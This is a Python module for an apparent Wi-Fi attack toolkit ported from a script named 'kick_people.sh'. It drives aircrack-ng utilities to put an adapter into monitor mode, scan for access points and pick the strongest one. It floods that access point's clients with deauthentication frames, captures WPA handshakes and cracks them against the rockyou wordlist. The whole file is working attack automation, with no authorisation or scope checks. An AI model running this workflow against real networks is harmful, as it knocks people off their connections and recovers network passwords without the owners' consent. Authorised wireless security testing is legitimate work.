"""Active Wi-Fi toolkit built on iw, airodump-ng, aireplay-ng and aircrack-ng.

This is a Python port of the standalone ``kick_people.sh`` workflow: verify the
adapter, switch the RTL8188EUS driver when needed, release the interface from
NetworkManager, enable monitor mode, scan for access points, deauthenticate
clients, capture handshakes/pcap files, and crack a captured handshake.

Everything runs as a child process and escalates with non-interactive ``sudo``
when the shell itself is not root, so a missing privilege fails cleanly instead
of hanging on a password prompt.
"""

from __future__ import annotations

import contextlib
import gzip
import os
import re
import shlex
import shutil
import signal
import subprocess
import sys
import time
from datetime import datetime
from pathlib import Path
from typing import Any

from ..utils.env import env
from .network import (
    _parse_airodump_csv,
    ensure_monitor_driver,
    find_airodump,
    interface_wireless_info,
    passive_scan,
    set_channel,
    set_monitor_mode,
    usb_device_id,
)

DEFAULT_USB_ID = "2357:010c"
DEFAULT_DRIVER = "8188eu"
DEFAULT_FALLBACK_DRIVER = "rtl8xxxu"
DEFAULT_SCAN_SECONDS = 15
DEFAULT_DEAUTH_COUNT = 20
DEFAULT_HANDSHAKE_SECONDS = 60
DEFAULT_PCAP_SECONDS = 30

# Medium, right-docked tool window. The geometry is clamped to the screen in
# ``xterm_geometry`` so it never grows past these values on large displays.
XTERM_COLUMNS = 100
XTERM_ROWS = 30
XTERM_FONT = "Monospace"
# Preferred font size. Auto-detected desktop fonts are capped at this size so
# tool windows stay compact and show more of airodump-ng's table.
XTERM_FONT_SIZE = 11
XTERM_FONT_MIN_SIZE = 8
XTERM_RIGHT_MARGIN = 40
XTERM_TOP_MARGIN = 60
# Keep the window open after the tool exits so its output is always readable.
XTERM_HOLD_SECONDS = 8

_FONT_SPEC_RE = re.compile(r"^(?P<family>.+?)(?:\s+(?P<size>\d+(?:\.\d+)?))?$")
_SCRIPT_LOG_RE = re.compile(r"^Script (?:started|done)\b.*$", re.MULTILINE)
_ANSI_RE = re.compile(r"\x1b\[[0-9;?]*[ -/]*[@-~]")

_REQUIRED_TOOLS = (
    "ip",
    "iw",
    "airodump-ng",
    "aireplay-ng",
    "aircrack-ng",
    "lsusb",
    "modinfo",
    "modprobe",
)


def output_dir() -> Path:
    """Return the directory used for scans, captures, and crack logs."""

    return Path(env("WIFI_OUTDIR") or "captures").expanduser()


def wordlist_path() -> Path:
    """Return the configured default wordlist path."""

    return Path(
        env("WORDLIST") or "/usr/share/wordlists/rockyou.txt"
    ).expanduser()


def preferred_driver() -> str:
    return env("WIFI_DRIVER") or DEFAULT_DRIVER


def fallback_driver() -> str:
    return env("WIFI_FALLBACK_DRIVER") or DEFAULT_FALLBACK_DRIVER


def usb_id() -> str:
    return env("WIFI_USB_ID") or DEFAULT_USB_ID


def _find_tool(name: str) -> str | None:
    for candidate in (
        shutil.which(name),
        f"/sbin/{name}",
        f"/usr/sbin/{name}",
        f"/usr/bin/{name}",
    ):
        if candidate and Path(candidate).exists():
            return str(candidate)
    return None


def missing_dependencies() -> list[str]:
    """Return required tools that are not installed."""

    return [name for name in _REQUIRED_TOOLS if _find_tool(name) is None]


def install_hint(missing: list[str]) -> str:
    packages: set[str] = set()
    for name in missing:
        if name in {"airodump-ng", "aireplay-ng", "aircrack-ng"}:
            packages.add("aircrack-ng")
        elif name == "iw":
            packages.add("iw")
        elif name in {"modinfo", "modprobe"}:
            packages.add("kmod")
        elif name == "lsusb":
            packages.add("usbutils")
        else:
            packages.add("iproute2")
    return f"install with: sudo apt install {' '.join(sorted(packages))}"


def _sudo_prefix() -> list[str]:
    if os.geteuid() == 0:
        return []
    return ["sudo"] if sys.stdin.isatty() else ["sudo", "-n"]


def _run(
    command: list[str], *, timeout: int | None = 60
) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        command,
        capture_output=True,
        text=True,
        timeout=timeout,
        check=False,
    )


def _run_root(
    command: list[str], *, timeout: int | None = 60
) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [*_sudo_prefix(), *command],
        capture_output=True,
        text=True,
        timeout=timeout,
        check=False,
    )


def _spawn_root(command: list[str]) -> subprocess.Popen[str]:
    return subprocess.Popen(
        [*_sudo_prefix(), *command],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
        text=True,
    )


def _needs_root(detail: str) -> bool:
    lowered = detail.lower()
    return any(
        marker in lowered
        for marker in ("password", "sudo", "not permitted", "operation not permitted")
    )


def _detail(result: subprocess.CompletedProcess[str]) -> str:
    return (result.stderr or result.stdout or "").strip()


def check_adapter(interface: str) -> tuple[bool, str]:
    """Verify the interface exists, is wireless, and looks like the USB adapter."""

    if not interface:
        return False, "no capture interface is configured"
    base = Path("/sys/class/net") / interface
    if not base.exists():
        return False, f"interface {interface} not found"
    info = interface_wireless_info(interface)
    if not info["wireless"]:
        return False, f"{interface} is not a wireless interface"

    identifier = usb_id()
    if identifier and _find_tool("lsusb") is not None:
        try:
            result = _run(["lsusb", "-d", identifier], timeout=10)
        except (OSError, subprocess.TimeoutExpired):
            result = None
        if result is not None and result.returncode != 0:
            return (
                True,
                f"{interface} is wireless, but USB adapter {identifier} was not detected",
            )
    device = usb_device_id(interface)
    suffix = f" (USB {device})" if device else ""
    return True, f"adapter ready: {interface}{suffix}"


def prepare_network_manager(interface: str) -> tuple[bool, str, str]:
    """Release the interface from NetworkManager, returning its prior state."""

    nmcli = _find_tool("nmcli")
    if nmcli is None:
        return True, "NetworkManager not installed; skipped", "unknown"

    previous = "unknown"
    try:
        state = _run(
            [nmcli, "-g", "GENERAL.MANAGED", "device", "show", interface], timeout=15
        )
        value = (state.stdout or "").strip().lower()
        if value in {"yes", "no"}:
            previous = value
    except (OSError, subprocess.TimeoutExpired):
        pass

    try:
        result = _run_root(
            [nmcli, "device", "set", interface, "managed", "no"], timeout=15
        )
    except (OSError, subprocess.TimeoutExpired) as exc:
        return False, f"could not release {interface} from NetworkManager: {exc}", previous
    if result.returncode != 0:
        detail = _detail(result)
        if _needs_root(detail):
            return False, "releasing the adapter requires root (sudo)", previous
        return False, detail or "could not release the adapter from NetworkManager", previous
    return True, "NetworkManager released the adapter", previous


def restore_network_manager(interface: str, previous: str) -> str:
    """Restore the interface to its previous NetworkManager managed state."""

    nmcli = _find_tool("nmcli")
    if nmcli is None or previous not in {"yes", "no"}:
        return "NetworkManager state unchanged"
    try:
        result = _run_root(
            [nmcli, "device", "set", interface, "managed", previous], timeout=15
        )
    except (OSError, subprocess.TimeoutExpired) as exc:
        return f"could not restore NetworkManager state: {exc}"
    if result.returncode != 0:
        return _detail(result) or "could not restore NetworkManager state"
    return f"NetworkManager managed={previous} restored"


def prepare(interface: str) -> tuple[bool, str, str]:
    """Run the full adapter/driver/NetworkManager/monitor-mode setup."""

    missing = missing_dependencies()
    if missing:
        return False, f"missing tools: {', '.join(missing)}; {install_hint(missing)}", "unknown"

    ok, adapter_message = check_adapter(interface)
    if not ok:
        return False, adapter_message, "unknown"

    ok, message = ensure_monitor_driver(
        interface, preferred=preferred_driver(), fallback=fallback_driver()
    )
    if not ok:
        return False, message, "unknown"

    ok, nm_message, previous = prepare_network_manager(interface)
    if not ok:
        return False, nm_message, previous

    ok, monitor_message = set_monitor_mode(interface, enable=True)
    if not ok:
        return False, monitor_message, previous
    return True, f"{adapter_message}; {nm_message}; {monitor_message}", previous


def restore(interface: str, nm_state: str = "unknown") -> str:
    """Return the adapter to managed mode and restore NetworkManager."""

    parts: list[str] = []
    if (Path("/sys/class/net") / interface).exists():
        ok, message = set_monitor_mode(interface, enable=False)
        parts.append(message if ok else f"monitor restore failed: {message}")
    parts.append(restore_network_manager(interface, nm_state))
    return "; ".join(parts)


def xterm_available() -> bool:
    """Return True when tool output can be shown in an xterm popup."""

    if _find_tool("xterm") is None:
        return False
    if not (os.environ.get("DISPLAY") or os.environ.get("WAYLAND_DISPLAY")):
        return False
    override = env("WIFI_XTERM")
    if override is not None:
        return override.strip().lower() not in {"0", "false", "no", "off"}
    return True


def xterm_scan_available() -> bool:
    """Backward-compatible alias for :func:`xterm_available`."""

    return xterm_available()


def _screen_size() -> tuple[int, int]:
    """Return the current screen size in pixels, with a sane fallback."""

    xrandr = _find_tool("xrandr")
    if xrandr is not None:
        with contextlib.suppress(OSError, subprocess.TimeoutExpired):
            result = _run([xrandr, "--current"], timeout=5)
            match = re.search(r"current\s+(\d+)\s*x\s*(\d+)", result.stdout or "")
            if match:
                return int(match.group(1)), int(match.group(2))
    return 1920, 1080


def xterm_geometry() -> str:
    """Return a medium xterm geometry docked to the right edge of the screen.

    X11 treats negative offsets as measured from the right/bottom edge, so
    ``-40+60`` keeps the window on the right no matter the actual pixel width.
    """

    width, height = _screen_size()
    columns = max(80, min(XTERM_COLUMNS, width // 12))
    rows = max(22, min(XTERM_ROWS, height // 24))
    return f"{columns}x{rows}-{XTERM_RIGHT_MARGIN}+{XTERM_TOP_MARGIN}"


def _quiet_output(command: list[str], *, timeout: int = 5) -> str:
    """Run a best-effort probe and return its trimmed stdout."""

    try:
        result = subprocess.run(
            command,
            capture_output=True,
            text=True,
            timeout=timeout,
            check=False,
        )
    except (OSError, subprocess.TimeoutExpired):
        return ""
    return (result.stdout or "").strip()


def _parse_font_spec(value: str) -> tuple[str | None, int | None]:
    """Split ``"Ubuntu Mono 13"`` into ``("Ubuntu Mono", 13)``."""

    cleaned = value.strip().strip("'\"").strip()
    if not cleaned:
        return None, None
    match = _FONT_SPEC_RE.match(cleaned)
    if match is None:
        return cleaned, None
    family = match.group("family").strip()
    size_text = match.group("size")
    size = int(float(size_text)) if size_text else None
    return (family or None), size


def _detected_font_size(size: int | None) -> int:
    """Return a compact size for a font detected from the desktop.

    Explicit ``WIFI_XTERM_FONT`` overrides are honored exactly; this cap only
    applies to automatic detection so tool windows do not inherit a large
    desktop font.
    """

    if size is None:
        return XTERM_FONT_SIZE
    return max(XTERM_FONT_MIN_SIZE, min(size, XTERM_FONT_SIZE))


def xterm_font() -> tuple[str, int]:
    """Return the xterm font, matching the desktop monospace font.

    Resolution order: ``NETARESENAL_WIFI_XTERM_FONT``, X resources, the GNOME
    monospace font, then fontconfig's default monospace family. A value such as
    ``"JetBrains Mono 12"`` sets both the family and the size. Auto-detected
    sizes are capped at :data:`XTERM_FONT_SIZE` unless the user set an explicit
    override.
    """

    override = env("WIFI_XTERM_FONT")
    if override:
        family, size = _parse_font_spec(override)
        if family:
            return family, size or XTERM_FONT_SIZE

    xrdb = _find_tool("xrdb")
    if xrdb is not None:
        resources = _quiet_output([xrdb, "-query"])
        for key in ("XTerm*faceName", "*faceName", "XTerm.VT100.faceName"):
            match = re.search(rf"^{re.escape(key)}:\s*(.+)$", resources, re.MULTILINE)
            if match:
                family, size = _parse_font_spec(match.group(1))
                if family:
                    return family, _detected_font_size(size)

    gsettings = _find_tool("gsettings")
    if gsettings is not None:
        value = _quiet_output(
            [gsettings, "get", "org.gnome.desktop.interface", "monospace-font-name"]
        )
        family, size = _parse_font_spec(value)
        if family:
            return family, _detected_font_size(size)

    fc_match = _find_tool("fc-match")
    if fc_match is not None:
        family = _quiet_output([fc_match, "-f", "%{family[0]}", "monospace"])
        if family:
            return family, XTERM_FONT_SIZE

    return XTERM_FONT, XTERM_FONT_SIZE


def _sudo_command(command: list[str]) -> str:
    """Quote a command for an xterm script, where sudo can prompt for a password.

    The xterm always has a TTY, so ``sudo -n`` (used by headless probes) would
    fail even though the user could type a password in the window.
    """

    prefix: list[str] = [] if os.geteuid() == 0 else ["sudo"]
    return " ".join(shlex.quote(part) for part in [*prefix, *command])


def _xterm_command(title: str, script: str) -> list[str] | None:
    xterm = _find_tool("xterm")
    if xterm is None:
        return None
    family, size = xterm_font()
    return [
        xterm,
        "-title",
        title,
        "-geometry",
        xterm_geometry(),
        "-fa",
        family,
        "-fs",
        str(size),
        "-e",
        "bash",
        "-c",
        script,
    ]


def _clean_tool_output(text: str) -> str:
    """Strip pty/typescript noise and ANSI escapes from captured tool output."""

    text = _SCRIPT_LOG_RE.sub("", text)
    text = _ANSI_RE.sub("", text)
    return text.replace("\r", "").strip()


def _xterm_script(
    command: str,
    log_path: Path | None = None,
    *,
    hold: int = XTERM_HOLD_SECONDS,
) -> str:
    """Wrap a shell command so output is visible and stays readable.

    When a log path is given, ``script`` runs the command on a pseudo-terminal
    and records it. That matters for full-screen tools such as ``airodump-ng``:
    piping their stdout through ``tee`` makes them think they are writing to a
    file, so the live table is buffered or missing entirely. The pty keeps the
    interactive display working while still producing a log for error messages.

    The trailing ``read`` keeps the window open after the tool exits. Without
    it, airodump-ng, aireplay-ng, and aircrack-ng often print their final
    status and exit immediately, so the window closes before it can be read.
    """

    lines = ["set -o pipefail"]
    recorder = _find_tool("script") if log_path is not None else None
    if log_path is not None and recorder is not None:
        lines.append(
            f"{shlex.quote(recorder)} -q -e -f -c {shlex.quote(command)} "
            f"{shlex.quote(str(log_path))}"
        )
        lines.append("status=$?")
    else:
        # No pty helper: keep the live output on the terminal rather than
        # piping it, even if that means no log is captured.
        lines.append(command)
        lines.append("status=$?")
    lines.append("echo")
    lines.append(
        f'echo "[netaresenal] exit $status - closing in {hold}s '
        '(press Enter to close now)."'
    )
    lines.append(f"read -r -t {hold} _ || true")
    lines.append("exit $status")
    return "\n".join(lines)


def _terminate_tree(process: subprocess.Popen[Any]) -> None:
    """Terminate xterm and every child in its own process group."""

    with contextlib.suppress(ProcessLookupError, PermissionError, OSError):
        os.killpg(os.getpgid(process.pid), signal.SIGTERM)
    with contextlib.suppress(subprocess.TimeoutExpired):
        process.wait(timeout=5)
    if process.poll() is None:
        with contextlib.suppress(ProcessLookupError, PermissionError, OSError):
            os.killpg(os.getpgid(process.pid), signal.SIGKILL)
        with contextlib.suppress(subprocess.TimeoutExpired):
            process.wait(timeout=5)


def _run_in_xterm(
    title: str,
    script: str,
    *,
    timeout: int | None,
    log_path: Path | None = None,
    keep_log: bool = False,
) -> tuple[int, str] | None:
    """Run a shell script in xterm and return its exit code and output.

    ``script`` is expected to tee its output to ``log_path`` when one is given,
    so the operator sees it live and the caller can still report errors after
    the window closes. Returns ``None`` when xterm cannot be started.
    """

    command = _xterm_command(title, script)
    if command is None:
        return None
    try:
        process = subprocess.Popen(
            command,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
    except OSError:
        return None

    try:
        returncode = process.wait(timeout=timeout)
    except subprocess.TimeoutExpired:
        _terminate_tree(process)
        returncode = -1

    output = ""
    if log_path is not None:
        with contextlib.suppress(OSError):
            output = _clean_tool_output(
                log_path.read_text(encoding="utf-8", errors="replace")
            )
        if not keep_log:
            with contextlib.suppress(OSError):
                log_path.unlink()
    return returncode, output


def _scan_with_xterm(
    interface: str, *, seconds: int, directory: Path
) -> tuple[list[dict[str, object]], str | None] | None:
    """Run airodump-ng inside xterm so the operator can watch it work.

    Returns ``None`` when the popup could not be started, which lets ``scan``
    fall back to the silent headless capture.
    """

    xterm = _find_tool("xterm")
    airodump = find_airodump()
    if xterm is None or airodump is None:
        return None

    stamp = int(time.time())
    prefix = directory / f"netaresenal_scan_{stamp}"
    error_log = directory / f".netaresenal_scan_{stamp}.err"
    scan_command = _sudo_command(
        [
            "timeout",
            "-s",
            "INT",
            str(max(1, seconds)),
            airodump,
            "--band",
            "abg",
            "--write",
            str(prefix),
            "--output-format",
            "csv",
            interface,
        ]
    )
    # Start the timer after sudo so a password prompt does not eat scan time.
    # ``script`` keeps airodump-ng on a pty (live table) and records a log.
    script = _xterm_script(scan_command, error_log)
    command = _xterm_command("netaresenal - airodump-ng scan", script)
    if command is None:
        return None

    try:
        process = subprocess.Popen(
            command,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
    except OSError:
        return None

    try:
        process.wait(timeout=seconds + 120)
    except subprocess.TimeoutExpired:
        _terminate_tree(process)

    csv_path = Path(f"{prefix}-01.csv")
    if not csv_path.exists():
        detail = ""
        with contextlib.suppress(OSError):
            detail = _clean_tool_output(
                error_log.read_text(encoding="utf-8", errors="replace")
            )
        with contextlib.suppress(OSError):
            error_log.unlink()
        if _needs_root(detail):
            return [], "requires root; grant sudo access or run as root"
        return [], detail or "airodump-ng produced no scan output"

    try:
        text = csv_path.read_text(encoding="utf-8", errors="replace")
    except OSError as exc:
        return [], f"could not read the scan results: {exc}"
    finally:
        with contextlib.suppress(OSError):
            error_log.unlink()

    for candidate in csv_path.parent.glob(f"{prefix.name}-01.*"):
        with contextlib.suppress(OSError):
            candidate.unlink()

    return _parse_airodump_csv(text), None


def scan(
    interface: str,
    *,
    seconds: int = DEFAULT_SCAN_SECONDS,
    popup: bool | None = None,
) -> tuple[list[dict[str, object]], str | None]:
    """Passively scan for access points with airodump-ng.

    When a graphical session and ``xterm`` are available the scan runs in a
    medium window docked to the right side of the screen; otherwise it falls
    back to a silent headless capture.
    """

    directory = output_dir()
    directory.mkdir(parents=True, exist_ok=True)
    if popup is None:
        popup = xterm_scan_available()
    if popup:
        result = _scan_with_xterm(interface, seconds=seconds, directory=directory)
        if result is not None:
            return result
    return passive_scan(interface, seconds=seconds, output_dir=str(directory))


def strongest_ap(aps: list[dict[str, object]]) -> dict[str, object] | None:
    """Return the access point with the strongest signal, if any."""

    if not aps:
        return None

    def signal_value(ap: dict[str, object]) -> float:
        value = ap.get("signal")
        return float(value) if isinstance(value, (int, float)) else float("-inf")

    return max(aps, key=signal_value)


def deauth(
    interface: str,
    bssid: str,
    channel: int | None = None,
    *,
    count: int = DEFAULT_DEAUTH_COUNT,
) -> tuple[bool, str]:
    """Send deauthentication frames to every client of one access point."""

    aireplay = _find_tool("aireplay-ng")
    if aireplay is None:
        return False, "aireplay-ng is not installed (install with: sudo apt install aircrack-ng)"
    if not interface_wireless_info(interface)["monitor_mode"]:
        return False, "interface is not in monitor mode; run `setup` first"
    if channel is not None:
        ok, message = set_channel(interface, channel)
        if not ok:
            return False, message

    command = [aireplay, "--deauth", str(count), "-a", bssid, interface]
    if xterm_available():
        directory = output_dir()
        directory.mkdir(parents=True, exist_ok=True)
        log_path = directory / f".deauth_{_timestamp()}.log"
        script = _xterm_script(_sudo_command(command), log_path)
        result = _run_in_xterm(
            "netaresenal - aireplay-ng deauth",
            script,
            timeout=150,
            log_path=log_path,
        )
        if result is not None:
            returncode, output = result
            if returncode == 0:
                return True, f"sent {count} deauth frames to {bssid}"
            if _needs_root(output):
                return False, "sending deauth frames requires root (sudo)"
            detail = output.splitlines()[-1] if output else ""
            return False, detail or "aireplay-ng failed"

    try:
        completed = _run_root(command, timeout=90)
    except (OSError, subprocess.TimeoutExpired) as exc:
        return False, f"aireplay-ng failed: {exc}"
    if completed.returncode != 0:
        detail = _detail(completed)
        if _needs_root(detail):
            return False, "sending deauth frames requires root (sudo)"
        return False, detail or "aireplay-ng failed"
    return True, f"sent {count} deauth frames to {bssid}"


def _timestamp() -> str:
    return datetime.now().strftime("%Y%m%d_%H%M%S")


def _capture(
    interface: str,
    bssid: str,
    channel: int | None,
    *,
    seconds: int,
    label: str,
    deauth_clients: bool,
) -> tuple[Path | None, str | None]:
    airodump = find_airodump()
    if airodump is None:
        return None, "airodump-ng is not installed (install with: sudo apt install aircrack-ng)"
    if not interface_wireless_info(interface)["monitor_mode"]:
        return None, "interface is not in monitor mode; run `setup` first"
    if channel is not None:
        ok, message = set_channel(interface, channel)
        if not ok:
            return None, message

    directory = output_dir()
    directory.mkdir(parents=True, exist_ok=True)
    prefix = directory / f"{label}_{_timestamp()}"
    command = [airodump, "-w", str(prefix), "--output-format", "pcap"]
    if channel is not None:
        command.extend(["-c", str(channel)])
    command.extend(["--bssid", bssid, interface])

    if xterm_available():
        log_path = directory / f".{label}_{_timestamp()}.log"
        scan = _sudo_command(
            ["timeout", "-s", "INT", str(max(1, seconds)), *command]
        )
        body = [f"{scan} &", "AIRODUMP_PID=$!"]
        if deauth_clients:
            aireplay = _find_tool("aireplay-ng")
            if aireplay is None:
                return None, "aireplay-ng is not installed"
            deauth_command = _sudo_command(
                [aireplay, "--deauth", "10", "-a", bssid, interface]
            )
            body.extend(["sleep 3", deauth_command])
        body.append("wait $AIRODUMP_PID")
        script = _xterm_script("{\n" + "\n".join(body) + "\n}", log_path)
        result = _run_in_xterm(
            f"netaresenal - airodump-ng {label}",
            script,
            timeout=seconds + 150,
            log_path=log_path,
        )
        if result is not None:
            _returncode, output = result
            captures = sorted(directory.glob(f"{prefix.name}-*.cap"))
            if captures:
                return captures[-1], None
            if _needs_root(output):
                return None, "capturing requires root (sudo)"
            detail = output.splitlines()[-1] if output else ""
            return None, detail or "airodump-ng produced no capture file"

    try:
        process = _spawn_root(command)
    except OSError as exc:
        return None, f"could not start airodump-ng: {exc}"

    started = time.monotonic()
    while time.monotonic() - started < 8.0:
        if process.poll() is not None or any(
            directory.glob(f"{prefix.name}-*.cap")
        ):
            break
        time.sleep(0.25)
    if process.poll() is not None:
        stderr = process.stderr.read().strip() if process.stderr else ""
        if _needs_root(stderr):
            return None, "capturing requires root (sudo)"
        return None, stderr or "airodump-ng exited immediately"

    if deauth_clients:
        aireplay = _find_tool("aireplay-ng")
        if aireplay is None:
            process.terminate()
            return None, "aireplay-ng is not installed"
        with contextlib.suppress(OSError, subprocess.TimeoutExpired):
            _run_root(
                [aireplay, "--deauth", "10", "-a", bssid, interface], timeout=30
            )

    remaining = seconds - (time.monotonic() - started)
    if remaining > 0:
        time.sleep(remaining)

    process.terminate()
    try:
        process.wait(timeout=10)
    except subprocess.TimeoutExpired:
        process.kill()
        process.wait(timeout=10)

    captures = sorted(directory.glob(f"{prefix.name}-*.cap"))
    if not captures:
        return None, "airodump-ng produced no capture file"
    return captures[-1], None


def capture_handshake(
    interface: str,
    bssid: str,
    channel: int | None,
    *,
    seconds: int = DEFAULT_HANDSHAKE_SECONDS,
) -> tuple[Path | None, str | None]:
    """Capture a WPA handshake while deauthenticating clients to force a reconnect."""

    return _capture(
        interface,
        bssid,
        channel,
        seconds=seconds,
        label="handshake",
        deauth_clients=True,
    )


def capture_pcap(
    interface: str,
    bssid: str,
    channel: int | None,
    *,
    seconds: int = DEFAULT_PCAP_SECONDS,
) -> tuple[Path | None, str | None]:
    """Capture traffic for one access point to a pcap file."""

    return _capture(
        interface,
        bssid,
        channel,
        seconds=seconds,
        label="pcap",
        deauth_clients=False,
    )


def resolve_wordlist(path: str) -> tuple[Path | None, str]:
    """Resolve a wordlist, transparently decompressing ``.gz`` files."""

    candidate = Path(path).expanduser()
    if candidate.suffix == ".gz" and candidate.is_file():
        plain = candidate.with_suffix("")
        if not plain.exists():
            try:
                with gzip.open(candidate, "rb") as source, plain.open("wb") as target:
                    shutil.copyfileobj(source, target)
            except OSError as exc:
                return None, f"could not decompress {candidate}: {exc}"
        candidate = plain
    elif not candidate.is_file():
        compressed = Path(f"{candidate}.gz")
        if compressed.is_file():
            try:
                with gzip.open(compressed, "rb") as source, candidate.open("wb") as target:
                    shutil.copyfileobj(source, target)
            except OSError as exc:
                return None, f"could not decompress {compressed}: {exc}"
    if not candidate.is_file():
        return None, f"wordlist not found: {path}"
    return candidate, ""


def crack(
    cap_file: Path,
    wordlist: str,
    bssid: str | None = None,
) -> tuple[bool, str, Path]:
    """Crack a captured handshake with aircrack-ng and return its log path."""

    aircrack = _find_tool("aircrack-ng")
    directory = output_dir()
    directory.mkdir(parents=True, exist_ok=True)
    log_path = directory / f"crack_{_timestamp()}.log"
    if aircrack is None:
        return (
            False,
            "aircrack-ng is not installed (install with: sudo apt install aircrack-ng)",
            log_path,
        )

    resolved, error = resolve_wordlist(wordlist)
    if resolved is None:
        return False, error, log_path

    command = [aircrack, "-w", str(resolved)]
    if bssid:
        command.extend(["-b", bssid])
    command.append(str(cap_file))

    output: str | None = None
    if xterm_available():
        script = _xterm_script(_sudo_command(command), log_path)
        result = _run_in_xterm(
            "netaresenal - aircrack-ng",
            script,
            timeout=None,
            log_path=log_path,
            keep_log=True,
        )
        if result is not None:
            output = result[1]

    if output is None:
        try:
            completed = _run_root(command, timeout=None)
        except (OSError, subprocess.TimeoutExpired) as exc:
            return False, f"aircrack-ng failed: {exc}", log_path
        output = (completed.stdout or "") + (completed.stderr or "")
        log_path.write_text(output, encoding="utf-8", errors="replace")

    if "KEY FOUND" in output.upper():
        key_lines = [
            line.strip()
            for line in output.splitlines()
            if "KEY FOUND" in line.upper()
        ]
        return True, key_lines[0] if key_lines else "KEY FOUND", log_path
    return False, "crack finished without KEY FOUND", log_path


def parse_scan_csv(path: Path) -> list[dict[str, object]]:
    """Parse an airodump-ng CSV file (kept for callers that own the file)."""

    try:
        text = path.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return []
    return _parse_airodump_csv(text)
